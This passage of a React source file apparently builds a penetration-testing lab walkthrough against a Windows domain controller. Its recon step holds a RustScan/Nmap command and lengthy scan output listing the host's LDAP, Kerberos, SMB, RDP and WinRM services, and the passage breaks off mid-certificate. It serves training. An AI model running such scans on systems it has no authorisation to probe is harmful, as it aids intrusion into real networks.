import { Fragment, useState, type ReactNode } from "react";
import { Check, Copy, Loader2, Play, RotateCcw, X } from "lucide-react";
import { Pill } from "../components/ui";
import bhGenericAll from "../assets/labs/alt_svc_genericall_yorinobu.png";
import bhGenericWrite from "../assets/labs/yorinobu_gw_soulkiller.png";

const GRAPH_IMAGES = {
  bhGenericAll,
  bhGenericWrite,
};

type LabCommand = {
  label: string;
  command: string;
  output: string;
};

type LabGraph = {
  src: keyof typeof GRAPH_IMAGES;
  alt: string;
  caption: string;
};

type LabStep = {
  n: string;
  title: string;
  goal: string;
  blocks: LabCommand[];
  graphs?: LabGraph[];
  what: string;
  why: string;
  look: string;
};

const STEPS: LabStep[] = [
{
  n: "01",
  title: "Recon",
  goal: "Map the host, domain, and every open service from one IP.",
  blocks: [
    {
      label: "bash",
      command: "sudo rustscan -a 10.1.223.19 --ulimit 5000 -b 500 -t 1500 -- -sC -sV -O -oA arasaka_full",
      output: ".----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.\n| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \\ |  `| |\n| .-. \\| {_} |.-._} } | |  .-._} }\\     }/  /\\  \\| |\\  |\n`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'\nThe Modern Day Port Scanner.\n________________________________________\n: http://discord.skerritt.blog         :\n: https://github.com/RustScan/RustScan :\n --------------------------------------\nYou miss 100% of the ports you don't scan. - RustScan\n\n[~] The config file is expected to be at \"/root/.rustscan.toml\"\n[~] Automatically increasing ulimit value to 5000.\nOpen 10.1.223.19:53\nOpen 10.1.223.19:88\nOpen 10.1.223.19:135\nOpen 10.1.223.19:139\nOpen 10.1.223.19:389\nOpen 10.1.223.19:445\nOpen 10.1.223.19:464\nOpen 10.1.223.19:593\nOpen 10.1.223.19:636\nOpen 10.1.223.19:3268\nOpen 10.1.223.19:3269\nOpen 10.1.223.19:3389\nOpen 10.1.223.19:5357\nOpen 10.1.223.19:5985\nOpen 10.1.223.19:9389\nOpen 10.1.223.19:49664\nOpen 10.1.223.19:49669\nOpen 10.1.223.19:49683\nOpen 10.1.223.19:49684\nOpen 10.1.223.19:53680\nOpen 10.1.223.19:53694\nOpen 10.1.223.19:53708\nOpen 10.1.223.19:53722\n[~] Starting Script(s)\n[>] Running script \"nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -sC -sV -O -oA arasaka_full\" on ip 10.1.223.19\nDepending on the complexity of the script, results may take some time to appear.\n[~] Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-22 11:31 +0600\nNSE: Loaded 158 scripts for scanning.\nNSE: Script Pre-scanning.\nNSE: Starting runlevel 1 (of 3) scan.\nInitiating NSE at 11:31\nCompleted NSE at 11:31, 0.00s elapsed\nNSE: Starting runlevel 2 (of 3) scan.\nInitiating NSE at 11:31\nCompleted NSE at 11:31, 0.00s elapsed\nNSE: Starting runlevel 3 (of 3) scan.\nInitiating NSE at 11:31\nCompleted NSE at 11:31, 0.00s elapsed\nInitiating Ping Scan at 11:31\nScanning 10.1.223.19 [4 ports]\nCompleted Ping Scan at 11:31, 0.27s elapsed (1 total hosts)\nmass_dns: Using DNS server 1.1.1.1\nmass_dns: Using DNS server 8.8.8.8\nInitiating Parallel DNS resolution of 1 host. at 11:31\nmass_dns: 0.00s 1/1 [#: 2, OK: 0, NX: 1, DR: 0, SF: 0, TR: 1, SY: 0]\nCompleted Parallel DNS resolution of 1 host. at 11:31, 0.50s elapsed\nInitiating SYN Stealth Scan at 11:31\nScanning 10.1.223.19 [23 ports]\nDiscovered open port 135/tcp on 10.1.223.19\nDiscovered open port 139/tcp on 10.1.223.19\nDiscovered open port 3389/tcp on 10.1.223.19\nDiscovered open port 53722/tcp on 10.1.223.19\nDiscovered open port 49669/tcp on 10.1.223.19\nDiscovered open port 53694/tcp on 10.1.223.19\nDiscovered open port 3268/tcp on 10.1.223.19\nDiscovered open port 53/tcp on 10.1.223.19\nDiscovered open port 445/tcp on 10.1.223.19\nDiscovered open port 636/tcp on 10.1.223.19\nDiscovered open port 593/tcp on 10.1.223.19\nDiscovered open port 389/tcp on 10.1.223.19\nDiscovered open port 5985/tcp on 10.1.223.19\nDiscovered open port 9389/tcp on 10.1.223.19\nDiscovered open port 3269/tcp on 10.1.223.19\nDiscovered open port 49664/tcp on 10.1.223.19\nDiscovered open port 88/tcp on 10.1.223.19\nDiscovered open port 49684/tcp on 10.1.223.19\nDiscovered open port 464/tcp on 10.1.223.19\nDiscovered open port 5357/tcp on 10.1.223.19\nDiscovered open port 53680/tcp on 10.1.223.19\nDiscovered open port 53708/tcp on 10.1.223.19\nDiscovered open port 49683/tcp on 10.1.223.19\nCompleted SYN Stealth Scan at 11:31, 0.56s elapsed (23 total ports)\nInitiating Service scan at 11:31\nScanning 23 services on 10.1.223.19\nCompleted Service scan at 11:31, 21.69s elapsed (23 services on 1 host)\nInitiating OS detection (try #1) against 10.1.223.19\nRetrying OS detection (try #2) against 10.1.223.19\nNSE: Script scanning 10.1.223.19.\nNSE: Starting runlevel 1 (of 3) scan.\nInitiating NSE at 11:31\nNSE Timing: About 99.38% done; ETC: 11:32 (0:00:00 remaining)\nNSE Timing: About 99.57% done; ETC: 11:32 (0:00:00 remaining)\nNSE Timing: About 99.78% done; ETC: 11:33 (0:00:00 remaining)\nCompleted NSE at 11:33, 121.06s elapsed\nNSE: Starting runlevel 2 (of 3) scan.\nInitiating NSE at 11:33\nCompleted NSE at 11:33, 4.28s elapsed\nNSE: Starting runlevel 3 (of 3) scan.\nInitiating NSE at 11:33\nCompleted NSE at 11:33, 0.00s elapsed\nNmap scan report for 10.1.223.19\nHost is up, received echo-reply ttl 126 (0.26s latency).\nScanned at 2026-12-22 11:31:16 +06 for 153s\n\nPORT      STATE SERVICE           REASON          VERSION\n53/tcp    open  domain            syn-ack ttl 126 Simple DNS Plus\n88/tcp    open  kerberos-sec      syn-ack ttl 126 Microsoft Windows Kerberos (server time: 2026-12-22 05:31:23Z)\n135/tcp   open  msrpc?            syn-ack ttl 126\n139/tcp   open  netbios-ssn?      syn-ack ttl 126\n!!389/tcp   open  ldap              syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local, Site: Default-First-Site-Name)\n| ssl-cert: Subject: commonName=DC01.hacksmarter.local\n| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.hacksmarter.local\n| Issuer: commonName=hacksmarter-DC01-CA/domainComponent=hacksmarter\n| Public Key type: rsa\n| Public Key bits: 2048\n| Signature Algorithm: sha256WithRSAEncryption\n| Not valid before: 2026-12-22T05:05:29\n| Not valid after:  2027-12-22T05:05:29\n| MD5:     458d 2b6b c6e1 47d3 2a75 4262 2ce7 4650\n| SHA-1:   d06d cbed 8a7f 8ed1 95a8 baa4 c1c8 dbab d6db f0d2\n| SHA-256: 29e4 aecb 941c 8a74 87bb 6f28 1fe9 cf33 7497 b656 f4ae 4535 b706 eb49 0085 eda4\n| -----BEGIN CERTIFICATE-----\n| MIIGWjCCBUKgAwIBAgITaQAAAANblvSvoyhglwAAAAAAAzANBgkqhkiG9w0BAQsF\n| ADBSMRUwEwYKCZImiZPyLGQBGRYFbG9jYWwxGzAZBgoJkiaJk/IsZAEZFgtoYWNr\n| c21hcnRlcjEcMBoGA1UEAxMTaGFja3NtYXJ0ZXItREMwMS1DQTAeFw0yNjEyMjIw\n| NTA1MjlaFw0yNzEyMjIwNTA1MjlaMCExHzAdBgNVBAMTFkRDMDEuaGFja3NtYXJ0\n| ZXIubG9jYWwwggEiMA0GCSqGSIb3DQEBAQUAA4IBDwAwggEKAoIBAQC5tS6iND8v\n| YeQfqFI2PgUITyDUSLfcubThCDJdWVoWPbC7jOUpkPrbHYFgKgYsSG5SAwWSul8Z\n| E8PPUVKVC+dhHtcw/4+wxKFXqq6fnbhxILbmXWjTVZnzWErEhH2zVTSQSOJACcxD\n| T8/PCfLiOnrfPigFF71SPxBe+MZv4tekjVHZKoekCF3hKbo8K2veR/aIEXiHvs9i\n| CwvRi69tFoCKPTvo8BQKnYvhRw9QL/f1hg78I/53O9uZFk1Go1nhe9ieC8v8QMpL\n| ov92rSXmo7G7/FyUZFejtwjYFT5SjzGweyPScrtIk5K1UIFbcBnOuI9xZBhE1vBa\n| 07s8hQa/ML/dAgMBAAGjggNYMIIDVDAvBgkrBgEEAYI3FAIEIh4gAEQAbwBtAGEA\n| aQBuAEMAbwBuAHQAcgBvAGwAbABlAHIwHQYDVR0lBBYwFAYIKwYBBQUHAwIGCCsG\n| AQUFBwMBMA4GA1UdDwEB/wQEAwIFoDB4BgkqhkiG9w0BCQ8EazBpMA4GCCqGSIb3\n| DQMCAgIAgDAOBggqhkiG9w0DBAICAIAwCwYJYIZIAWUDBAEqMAsGCWCGSAFlAwQB\n| LTALBglghkgBZQMEAQIwCwYJYIZIAWUDBAEFMAcGBSsOAwIHMAoGCCqGSIb3DQMH\n| MB0GA1UdDgQWBBSDHKrCHPH0+bxnc7I8KQbLI/RWiTAfBgNVHSMEGDAWgBRyXthk\n| ONN3zJPSEEp+rHeXhgFBMTCB1AYDVR0fBIHMMIHJMIHGoIHDoIHAhoG9bGRhcDov\n| Ly9DTj1oYWNrc21hcnRlci1EQzAxLUNBLENOPURDMDEsQ049Q0RQLENOPVB1Ymxp\n| YyUyMEtleSUyMFNlcnZpY2VzLENOPVNlcnZpY2VzLENOPUNvbmZpZ3VyYXRpb24s\n| REM9aGFja3NtYXJ0ZXIsREM9bG9jYWw/Y2VydGlmaWNhdGVSZXZvY2F0aW9uTGlz\n| dD9iYXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1dGlvblBvaW50MIHLBggrBgEF\n| BQcBAQSBvjCBuzCBuAYIKwYBBQUHMAKGgatsZGFwOi8vL0NOPWhhY2tzbWFydGVy\n| LURDMDEtQ0EsQ049QUlBLENOPVB1YmxpYyUyMEtleSUyMFNlcnZpY2VzLENOPVNl\n| cnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9aGFja3NtYXJ0ZXIsREM9bG9jYWw/\n| Y0FDZXJ0aWZpY2F0ZT9iYXNlP29iamVjdENsYXNzPWNlcnRpZmljYXRpb25BdXRo\n| b3JpdHkwQgYDVR0RBDswOaAfBgkrBgEEAYI3GQGgEgQQPs7PEBOOh0WTDf6YzjqV\n| BYIWREMwMS5oYWNrc21hcnRlci5sb2NhbDBPBgkrBgEEAYI3GQIEQjBAoD4GCisG\n| AQQBgjcZAgGgMAQuUy0xLTUtMjEtMzE1NDQxMzQ3MC0zMzQwNzM3MDI2LTI3NDg3\n| MjU3OTktMTAwMDANBgkqhkiG9w0BAQsFAAOCAQEAIjfuK0EfI1xVk5Vzg7gKw5kc\n| qgATNHK0NFr9IRb6rAc6MCI523Lhx/+G4YbaBejDiMEztZpF0fqffwdQMZUFlXJG\n| y3uP5Z8lI9lT+B23hVDMuEybtDI8gxAaLjaWmJR5SV344whxYYEDz9JRJXDyfRUX\n| en8ORgpFz4voFxlcXuCKthRqItegP+nT6qXH2GgsQNzZK+LEVflqrlY0gn8IWxk+\n| Rzo9oz61a6Oy/GbJhEPS84EtoPu752RD+kCtmp4CzxWu+iI6vvJJvK1LIdsNCiOz\n| kXaW9d68DpXTUOIpQWs01uwKmDqq87sdsq1lTT3LccydtKlTQPdLBWZInOPVAQ==\n|_-----END CERTIFICATE-----\n|_ssl-date: TLS randomness does not represent time\n445/tcp   open  microsoft-ds?     syn-ack ttl 126\n464/tcp   open  kpasswd5?         syn-ack ttl 126\n593/tcp   open  ncacn_http        syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0\n636/tcp   open  ssl/ldapssl?      syn-ack ttl 126\n|_ssl-date: TLS randomness does not represent time\n| ssl-cert: Subject: commonName=DC01.hacksmarter.local\n| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.hacksmarter.local\n| Issuer: commonName=hacksmarter-DC01-CA/domainComponent=hacksmarter\n| Public Key type: rsa\n| Public Key bits: 2048\n| Signature Algorithm: sha256WithRSAEncryption\n| Not valid before: 2026-12-22T05:05:29\n| Not valid after:  2027-12-22T05:05:29\n| MD5:     458d 2b6b c6e1 47d3 2a75 4262 2ce7 4650\n| SHA-1:   d06d cbed 8a7f 8ed1 95a8 baa4 c1c8 dbab d6db f0d2\n| SHA-256: 29e4 aecb 941c 8a74 87bb 6f28 1fe9 cf33 7497 b656 f4ae 4535 b706 eb49 0085 eda4\n| -----BEGIN CERTIFICATE-----\n| MIIGWjCCBUKgAwIBAgITaQAAAANblvSvoyhglwAAAAAAAzANBgkqhkiG9w0BAQsF\n| ADBSMRUwEwYKCZImiZPyLGQBGRYFbG9jYWwxGzAZBgoJkiaJk/IsZAEZFgtoYWNr\n| c21hcnRlcjEcMBoGA1UEAxMTaGFja3NtYXJ0ZXItREMwMS1DQTAeFw0yNjEyMjIw\n| NTA1MjlaFw0yNzEyMjIwNTA1MjlaMCExHzAdBgNVBAMTFkRDMDEuaGFja3NtYXJ0\n| ZXIubG9jYWwwggEiMA0GCSqGSIb3DQEBAQUAA4IBDwAwggEKAoIBAQC5tS6iND8v\n| YeQfqFI2PgUITyDUSLfcubThCDJdWVoWPbC7jOUpkPrbHYFgKgYsSG5SAwWSul8Z\n| E8PPUVKVC+dhHtcw/4+wxKFXqq6fnbhxILbmXWjTVZnzWErEhH2zVTSQSOJACcxD\n| T8/PCfLiOnrfPigFF71SPxBe+MZv4tekjVHZKoekCF3hKbo8K2veR/aIEXiHvs9i\n| CwvRi69tFoCKPTvo8BQKnYvhRw9QL/f1hg78I/53O9uZFk1Go1nhe9ieC8v8QMpL\n| ov92rSXmo7G7/FyUZFejtwjYFT5SjzGweyPScrtIk5K1UIFbcBnOuI9xZBhE1vBa\n| 07s8hQa/ML/dAgMBAAGjggNYMIIDVDAvBgkrBgEEAYI3FAIEIh4gAEQAbwBtAGEA\n| aQBuAEMAbwBuAHQAcgBvAGwAbABlAHIwHQYDVR0lBBYwFAYIKwYBBQUHAwIGCCsG\n| AQUFBwMBMA4GA1UdDwEB/wQEAwIFoDB4BgkqhkiG9w0BCQ8EazBpMA4GCCqGSIb3\n| DQMCAgIAgDAOBggqhkiG9w0DBAICAIAwCwYJYIZIAWUDBAEqMAsGCWCGSAFlAwQB\n| LTALBglghkgBZQMEAQIwCwYJYIZIAWUDBAEFMAcGBSsOAwIHMAoGCCqGSIb3DQMH\n| MB0GA1UdDgQWBBSDHKrCHPH0+bxnc7I8KQbLI/RWiTAfBgNVHSMEGDAWgBRyXthk\n| ONN3zJPSEEp+rHeXhgFBMTCB1AYDVR0fBIHMMIHJMIHGoIHDoIHAhoG9bGRhcDov\n| Ly9DTj1oYWNrc21hcnRlci1EQzAxLUNBLENOPURDMDEsQ049Q0RQLENOPVB1Ymxp\n| YyUyMEtleSUyMFNlcnZpY2VzLENOPVNlcnZpY2VzLENOPUNvbmZpZ3VyYXRpb24s\n| REM9aGFja3NtYXJ0ZXIsREM9bG9jYWw/Y2VydGlmaWNhdGVSZXZvY2F0aW9uTGlz\n| dD9iYXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1dGlvblBvaW50MIHLBggrBgEF\n| BQcBAQSBvjCBuzCBuAYIKwYBBQUHMAKGgatsZGFwOi8vL0NOPWhhY2tzbWFydGVy\n| LURDMDEtQ0EsQ049QUlBLENOPVB1YmxpYyUyMEtleSUyMFNlcnZpY2VzLENOPVNl\n| cnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9aGFja3NtYXJ0ZXIsREM9bG9jYWw/\n| Y0FDZXJ0aWZpY2F0ZT9iYXNlP29iamVjdENsYXNzPWNlcnRpZmljYXRpb25BdXRo\n| b3JpdHkwQgYDVR0RBDswOaAfBgkrBgEEAYI3GQGgEgQQPs7PEBOOh0WTDf6YzjqV\n| BYIWREMwMS5oYWNrc21hcnRlci5sb2NhbDBPBgkrBgEEAYI3GQIEQjBAoD4GCisG\n| AQQBgjcZAgGgMAQuUy0xLTUtMjEtMzE1NDQxMzQ3MC0zMzQwNzM3MDI2LTI3NDg3\n| MjU3OTktMTAwMDANBgkqhkiG9w0BAQsFAAOCAQEAIjfuK0EfI1xVk5Vzg7gKw5kc\n| qgATNHK0NFr9IRb6rAc6MCI523Lhx/+G4YbaBejDiMEztZpF0fqffwdQMZUFlXJG\n| y3uP5Z8lI9lT+B23hVDMuEybtDI8gxAaLjaWmJR5SV344whxYYEDz9JRJXDyfRUX\n| en8ORgpFz4voFxlcXuCKthRqItegP+nT6qXH2GgsQNzZK+LEVflqrlY0gn8IWxk+\n| Rzo9oz61a6Oy/GbJhEPS84EtoPu752RD+kCtmp4CzxWu+iI6vvJJvK1LIdsNCiOz\n| kXaW9d68DpXTUOIpQWs01uwKmDqq87sdsq1lTT3LccydtKlTQPdLBWZInOPVAQ==\n|_-----END CERTIFICATE-----\n!!3268/tcp  open  ldap              syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local, Site: Default-First-Site-Name)\n|_ssl-date: TLS randomness does not represent time\n| ssl-cert: Subject: commonName=DC01.hacksmarter.local\n| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.hacksmarter.local\n| Issuer: commonName=hacksmarter-DC01-CA/domainComponent=hacksmarter\n| Public Key type: rsa\n| Public Key bits: 2048\n| Signature Algorithm: sha256WithRSAEncryption\n| Not valid before: 2026-12-22T05:05:29\n| Not valid after:  2027-12-22T05:05:29\n| MD5:     458d 2b6b c6e1 47d3 2a75 4262 2ce7 4650\n| SHA-1:   d06d cbed 8a7f 8ed1 95a8 baa4 c1c8 dbab d6db f0d2\n| SHA-256: 29e4 aecb 941c 8a74 87bb 6f28 1fe9 cf33 7497 b656 f4ae 4535 b706 eb49 0085 eda4\n| -----BEGIN CERTIFICATE-----\n| MIIGWjCCBUKgAwIBAgITaQAAAANblvSvoyhglwAAAAAAAzANBgkqhkiG9w0BAQsF\n| ADBSMRUwEwYKCZImiZPyLGQBGRYFbG9jYWwxGzAZBgoJkiaJk/IsZAEZFgtoYWNr\n| c21hcnRlcjEcMBoGA1UEAxMTaGFja3NtYXJ0ZXItREMwMS1DQTAeFw0yNjEyMjIw\n| NTA1MjlaFw0yNzEyMjIwNTA1MjlaMCExHzAdBgNVBAMTFkRDMDEuaGFja3NtYXJ0\n| ZXIubG9jYWwwggEiMA0GCSqGSIb3DQEBAQUAA4IBDwAwggEKAoIBAQC5tS6iND8v\n| YeQfqFI2PgUITyDUSLfcubThCDJdWVoWPbC7jOUpkPrbHYFgKgYsSG5SAwWSul8Z\n| E8PPUVKVC+dhHtcw/4+wxKFXqq6fnbhxILbmXWjTVZnzWErEhH2zVTSQSOJACcxD\n| T8/PCfLiOnrfPigFF71SPxBe+MZv4tekjVHZKoekCF3hKbo8K2veR/aIEXiHvs9i\n| CwvRi69tFoCKPTvo8BQKnYvhRw9QL/f1hg78I/53O9uZFk1Go1nhe9ieC8v8QMpL\n| ov92rSXmo7G7/FyUZFejtwjYFT5SjzGweyPScrtIk5K1UIFbcBnOuI9xZBhE1vBa\n| 07s8hQa/ML/dAgMBAAGjggNYMIIDVDAvBgkrBgEEAYI3FAIEIh4gAEQAbwBtAGEA\n| aQBuAEMAbwBuAHQAcgBvAGwAbABlAHIwHQYDVR0lBBYwFAYIKwYBBQUHAwIGCCsG\n| AQUFBwMBMA4GA1UdDwEB/wQEAwIFoDB4BgkqhkiG9w0BCQ8EazBpMA4GCCqGSIb3\n| DQMCAgIAgDAOBggqhkiG9w0DBAICAIAwCwYJYIZIAWUDBAEqMAsGCWCGSAFlAwQB\n| LTALBglghkgBZQMEAQIwCwYJYIZIAWUDBAEFMAcGBSsOAwIHMAoGCCqGSIb3DQMH\n| MB0GA1UdDgQWBBSDHKrCHPH0+bxnc7I8KQbLI/RWiTAfBgNVHSMEGDAWgBRyXthk\n| ONN3zJPSEEp+rHeXhgFBMTCB1AYDVR0fBIHMMIHJMIHGoIHDoIHAhoG9bGRhcDov\n| Ly9DTj1oYWNrc21hcnRlci1EQzAxLUNBLENOPURDMDEsQ049Q0RQLENOPVB1Ymxp\n| YyUyMEtleSUyMFNlcnZpY2VzLENOPVNlcnZpY2VzLENOPUNvbmZpZ3VyYXRpb24s\n| REM9aGFja3NtYXJ0ZXIsREM9bG9jYWw/Y2VydGlmaWNhdGVSZXZvY2F0aW9uTGlz\n| dD9iYXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1dGlvblBvaW50MIHLBggrBgEF\n| BQcBAQSBvjCBuzCBuAYIKwYBBQUHMAKGgatsZGFwOi8vL0NOPWhhY2tzbWFydGVy\n| LURDMDEtQ0EsQ049QUlBLENOPVB1YmxpYyUyMEtleSUyMFNlcnZpY2VzLENOPVNl\n| cnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9aGFja3NtYXJ0ZXIsREM9bG9jYWw/\n| Y0FDZXJ0aWZpY2F0ZT9iYXNlP29iamVjdENsYXNzPWNlcnRpZmljYXRpb25BdXRo\n| b3JpdHkwQgYDVR0RBDswOaAfBgkrBgEEAYI3GQGgEgQQPs7PEBOOh0WTDf6YzjqV\n| BYIWREMwMS5oYWNrc21hcnRlci5sb2NhbDBPBgkrBgEEAYI3GQIEQjBAoD4GCisG\n| AQQBgjcZAgGgMAQuUy0xLTUtMjEtMzE1NDQxMzQ3MC0zMzQwNzM3MDI2LTI3NDg3\n| MjU3OTktMTAwMDANBgkqhkiG9w0BAQsFAAOCAQEAIjfuK0EfI1xVk5Vzg7gKw5kc\n| qgATNHK0NFr9IRb6rAc6MCI523Lhx/+G4YbaBejDiMEztZpF0fqffwdQMZUFlXJG\n| y3uP5Z8lI9lT+B23hVDMuEybtDI8gxAaLjaWmJR5SV344whxYYEDz9JRJXDyfRUX\n| en8ORgpFz4voFxlcXuCKthRqItegP+nT6qXH2GgsQNzZK+LEVflqrlY0gn8IWxk+\n| Rzo9oz61a6Oy/GbJhEPS84EtoPu752RD+kCtmp4CzxWu+iI6vvJJvK1LIdsNCiOz\n| kXaW9d68DpXTUOIpQWs01uwKmDqq87sdsq1lTT3LccydtKlTQPdLBWZInOPVAQ==\n|_-----END CERTIFICATE-----\n3269/tcp  open  globalcatLDAPssl? syn-ack ttl 126\n|_ssl-date: TLS randomness does not represent time\n| ssl-cert: Subject: commonName=DC01.hacksmarter.local\n| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.hacksmarter.local\n| Issuer: commonName=hacksmarter-DC01-CA/domainComponent=hacksmarter\n| Public Key type: rsa\n| Public Key bits: 2048\n| Signature Algorithm: sha256WithRSAEncryption\n| Not valid before: 2026-12-22T05:05:29\n| Not valid after:  2027-12-22T05:05:29\n| MD5:     458d 2b6b c6e1 47d3 2a75 4262 2ce7 4650\n| SHA-1:   d06d cbed 8a7f 8ed1 95a8 baa4 c1c8 dbab d6db f0d2\n| SHA-256: 29e4 aecb 941c 8a74 87bb 6f28 1fe9 cf33 7497 b656 f4ae 4535 b706 eb49 0085 eda4\n| -----BEGIN CERTIFICATE-----\n| MIIGWjCCBUKgAwIBAgITaQAAAANblvSvoyhglwAAAAAAAzANBgkqhkiG9w0BAQsF\n| ADBSMRUwEwYKCZImiZPyLGQBGRYFbG9jYWwxGzAZBgoJkiaJk/IsZAEZFgtoYWNr\n| c21hcnRlcjEcMBoGA1UEAxMTaGFja3NtYXJ0ZXItREMwMS1DQTAeFw0yNjEyMjIw\n| NTA1MjlaFw0yNzEyMjIwNTA1MjlaMCExHzAdBgNVBAMTFkRDMDEuaGFja3NtYXJ0\n| ZXIubG9jYWwwggEiMA0GCSqGSIb3DQEBAQUAA4IBDwAwggEKAoIBAQC5tS6iND8v\n| YeQfqFI2PgUITyDUSLfcubThCDJdWVoWPbC7jOUpkPrbHYFgKgYsSG5SAwWSul8Z\n| E8PPUVKVC+dhHtcw/4+wxKFXqq6fnbhxILbmXWjTVZnzWErEhH2zVTSQSOJACcxD\n| T8/PCfLiOnrfPigFF71SPxBe+MZv4tekjVHZKoekCF3hKbo8K2veR/aIEXiHvs9i\n| CwvRi69tFoCKPTvo8BQKnYvhRw9QL/f1hg78I/53O9uZFk1Go1nhe9ieC8v8QMpL\n| ov92rSXmo7G7/FyUZFejtwjYFT5SjzGweyPScrtIk5K1UIFbcBnOuI9xZBhE1vBa\n| 07s8hQa/ML/dAgMBAAGjggNYMIIDVDAvBgkrBgEEAYI3FAIEIh4gAEQAbwBtAGEA\n| aQBuAEMAbwBuAHQAcgBvAGwAbABlAHIwHQYDVR0lBBYwFAYIKwYBBQUHAwIGCCsG\n| AQUFBwMBMA4GA1UdDwEB/wQEAwIFoDB4BgkqhkiG9w0BCQ8EazBpMA4GCCqGSIb3\n| DQMCAgIAgDAOBggqhkiG9w0DBAICAIAwCwYJYIZIAWUDBAEqMAsGCWCGSAFlAwQB\n| LTALBglghkgBZQMEAQIwCwYJYIZIAWUDBAEFMAcGBSsOAwIHMAoGCCqGSIb3DQMH\n| MB0GA1UdDgQWBBSDHKrCHPH0+bxnc7I8KQbLI/RWiTAfBgNVHSMEGDAWgBRyXthk\n| ONN3zJPSEEp+rHeXhgFBMTCB1AYDVR0fBIHMMIHJMIHGoIHDoIHAhoG9bGRhcDov\n| Ly9DTj1oYWNrc21hcnRlci1EQzAxLUNBLENOPURDMDEsQ049Q0RQLENOPVB1Ymxp\n| YyUyMEtleSUyMFNlcnZpY2VzLENOPVNlcnZpY2VzLENOPUNvbmZpZ3VyYXRpb24s\n| REM9aGFja3NtYXJ0ZXIsREM9bG9jYWw/Y2VydGlmaWNhdGVSZXZvY2F0aW9uTGlz\n| dD9iYXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1dGlvblBvaW50MIHLBggrBgEF\n| BQcBAQSBvjCBuzCBuAYIKwYBBQUHMAKGgatsZGFwOi8vL0NOPWhhY2tzbWFydGVy\n| LURDMDEtQ0EsQ049QUlBLENOPVB1YmxpYyUyMEtleSUyMFNlcnZpY2VzLENOPVNl\n| cnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9aGFja3NtYXJ0ZXIsREM9bG9jYWw/\n| Y0FDZXJ0aWZpY2F0ZT9iYXNlP29iamVjdENsYXNzPWNlcnRpZmljYXRpb25BdXRo\n| b3JpdHkwQgYDVR0RBDswOaAfBgkrBgEEAYI3GQGgEgQQPs7PEBOOh0WTDf6YzjqV\n| BYIWREMwMS5oYWNrc21hcnRlci5sb2NhbDBPBgkrBgEEAYI3GQIEQjBAoD4GCisG\n| AQQBgjcZAgGgMAQuUy0xLTUtMjEtMzE1NDQxMzQ3MC0zMzQwNzM3MDI2LTI3NDg3\n| MjU3OTktMTAwMDANBgkqhkiG9w0BAQsFAAOCAQEAIjfuK0EfI1xVk5Vzg7gKw5kc\n| qgATNHK0NFr9IRb6rAc6MCI523Lhx/+G4YbaBejDiMEztZpF0fqffwdQMZUFlXJG\n| y3uP5Z8lI9lT+B23hVDMuEybtDI8gxAaLjaWmJR5SV344whxYYEDz9JRJXDyfRUX\n| en8ORgpFz4voFxlcXuCKthRqItegP+nT6qXH2GgsQNzZK+LEVflqrlY0gn8IWxk+\n| Rzo9oz61a6Oy/GbJhEPS84EtoPu752RD+kCtmp4CzxWu+iI6vvJJvK1LIdsNCiOz\n| kXaW9d68DpXTUOIpQWs01uwKmDqq87sdsq1lTT3LccydtKlTQPdLBWZInOPVAQ==\n|_-----END CERTIFICATE-----\n3389/tcp  open  ms-wbt-server     syn-ack ttl 126 Microsoft Terminal Services\n|_ssl-date: 2026-12-22T05:33:45+00:00; 0s from scanner time.\n| rdp-ntlm-info:\n|   Target_Name: HACKSMARTER\n|   NetBIOS_Domain_Name: HACKSMARTER\n!!|   NetBIOS_Computer_Name: DC01\n|   DNS_Domain_Name: hacksmarter.local\n!!|   DNS_Computer_Name: DC01.hacksmarter.local\n|   DNS_Tree_Name: hacksmarter.local\n!!|   Product_Version: 10.0.20348\n|_  System_Time: 2026-12-22T05:31:44+00:00\n| ssl-cert: Subject: commonName=DC01.hacksmarter.local\n| Issuer: commonName=DC01.hacksmarter.local\n| Public Key type: rsa\n| Public Key bits: 2048\n| Signature Algorithm: sha256WithRSAEncryption\n| Not valid before: 2026-12-21T05:14:37\n| Not valid after:  2027-06-22T05:14:37\n| MD5:     63a5 a0bd be4f 4abe 3e3b ec1a 0205 6782\n| SHA-1:   eb79 1dcf 7c0c 4621 d8fc 5950 4f8a 7cf6 6fe1 5053\n| SHA-256: 22eb 0190 c264 fba9 7358 0eda f9c9 2a7e 1587 6df2 ab01 6ba9 61f3 730d 7228 2163\n| -----BEGIN CERTIFICATE-----\n| MIIC8DCCAdigAwIBAgIQInmUlo5aA4xIG2bu1qvB0jANBgkqhkiG9w0BAQsFADAh\n| MR8wHQYDVQQDExZEQzAxLmhhY2tzbWFydGVyLmxvY2FsMB4XDTI2MTIyMTA1MTQz\n| N1oXDTI3MDYyMjA1MTQzN1owITEfMB0GA1UEAxMWREMwMS5oYWNrc21hcnRlci5s\n| b2NhbDCCASIwDQYJKoZIhvcNAQEBBQADggEPADCCAQoCggEBANklGzNn7/7TtEta\n| wFb6DQi5DIH66RRwBWYpxzmnwC464jDzD1QdTtCUW9sEDPW2rIHY7vSh3VokyJXB\n| dUXDlVhzWPwUJ9CHAyPAT6J2rEEgeYO23q6LkJEoHnxnDuOMa+gF4DnNsMioMcg5\n| e7dCdKRgR/CbvdfMREWVTAwd5zph+4gYQCKSz1YGJ5PDTXbZLUDYOG5Ebh9Q1liO\n| Y+kVcIko35hkKqSH+SqjUpHSFHoYpDbnhxHom0Z73fsXOJ7YTc1muHIgwnz7K2cu\n| 